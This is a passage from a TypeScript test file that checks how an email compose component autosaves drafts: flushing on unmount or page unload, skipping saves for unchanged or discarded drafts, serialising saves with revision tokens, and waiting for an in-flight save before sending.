      expect(copy.subject).toBe('Draft changed')
    })

    it('flushes edits that are still waiting for autosave when the composer unmounts or the window unloads', async () => {
      renderCompose({ draft: existing })
      fireEvent.change(rowInput('Subject'), { target: { value: 'Typed just before leaving' } })
      expect(api.mail.drafts.save).not.toHaveBeenCalled()
      cleanup()
      expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
      expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ id: 'existing', subject: 'Typed just before leaving', expectedUpdatedAt: existing.updatedAt }))

      api.mail.drafts.save.mockClear()
      renderCompose({ draft: existing })
      fireEvent.change(rowInput('Subject'), { target: { value: 'Typed before quitting' } })
      fireEvent(window, new Event('beforeunload'))
      expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
      expect(api.mail.drafts.save).toHaveBeenCalledWith(expect.objectContaining({ subject: 'Typed before quitting' }))
      // The save is still in flight, so the later page hide and unmount do not start a second one.
      fireEvent(window, new Event('pagehide'))
      cleanup()
      expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
    })

    it('does not save on unmount when nothing changed or the draft was discarded', async () => {
      const user = userEvent.setup()
      renderCompose({ draft: existing })
      cleanup()
      expect(api.mail.drafts.save).not.toHaveBeenCalled()

      const callbacks = renderCompose({ draft: existing })
      fireEvent.change(rowInput('Subject'), { target: { value: 'Unwanted' } })
      await user.click(screen.getByRole('button', { name: /Discard/ }))
      await waitFor(() => expect(callbacks.onClose).toHaveBeenCalled())
      cleanup()
      expect(api.mail.drafts.delete).toHaveBeenCalledWith('existing')
      expect(api.mail.drafts.save).not.toHaveBeenCalled()
    })

    it('runs one save at a time and gives the trailing save the revision the previous one returned', async () => {
      vi.useFakeTimers({ shouldAdvanceTime: true })
      try {
        let release!: (value: MailDraftResult) => void
        api.mail.drafts.save.mockImplementationOnce(() => new Promise<MailDraftResult>((resolve) => { release = resolve }))
        renderCompose({ draft: existing })
        fireEvent.change(rowInput('Subject'), { target: { value: 'First' } })
        await vi.advanceTimersByTimeAsync(1_300)
        expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
        expect(api.mail.drafts.save).toHaveBeenLastCalledWith(expect.objectContaining({ subject: 'First', expectedUpdatedAt: existing.updatedAt }))

        fireEvent.change(rowInput('Subject'), { target: { value: 'Second' } })
        await vi.advanceTimersByTimeAsync(1_300)
        fireEvent.change(rowInput('Subject'), { target: { value: 'Third' } })
        await vi.advanceTimersByTimeAsync(1_300)
        expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)

        release({ ...result(), id: 'existing', updatedAt: '2026-08-08T10:00:05Z', remoteRevision: 'remote-2' })
        await waitFor(() => expect(api.mail.drafts.save).toHaveBeenCalledTimes(2))
        expect(api.mail.drafts.save).toHaveBeenLastCalledWith(expect.objectContaining({ subject: 'Third', expectedUpdatedAt: '2026-08-08T10:00:05Z', expectedRemoteRevision: 'remote-2' }))
        await vi.advanceTimersByTimeAsync(3_000)
        expect(api.mail.drafts.save).toHaveBeenCalledTimes(2)
      } finally {
        vi.useRealTimers()
      }
    })

    it('waits for an in-flight save before sending so the send carries the current revision', async () => {
      vi.useFakeTimers({ shouldAdvanceTime: true })
      try {
        let release!: (value: MailDraftResult) => void
        api.mail.drafts.save.mockImplementationOnce(() => new Promise<MailDraftResult>((resolve) => { release = resolve }))
        const callbacks = renderCompose({ draft: existing })
        fireEvent.change(rowInput('Subject'), { target: { value: 'Ready' } })
        await vi.advanceTimersByTimeAsync(1_300)
        expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
        fireEvent.click(screen.getByRole('button', { name: /^Send$/ }))
        await vi.advanceTimersByTimeAsync(200)
        expect(api.mail.drafts.send).not.toHaveBeenCalled()
        expect(screen.getByRole('button', { name: /Queuing/ })).toBeDisabled()

        release({ ...result(), id: 'existing', updatedAt: '2026-08-08T10:00:05Z' })
        await waitFor(() => expect(api.mail.drafts.send).toHaveBeenCalledWith(expect.objectContaining({ subject: 'Ready', expectedUpdatedAt: '2026-08-08T10:00:05Z' })))
        await waitFor(() => expect(callbacks.onClose).toHaveBeenCalled())
        cleanup()
        expect(api.mail.drafts.save).toHaveBeenCalledTimes(1)
      } finally {
        vi.useRealTimers()
      }
    })
  })
})
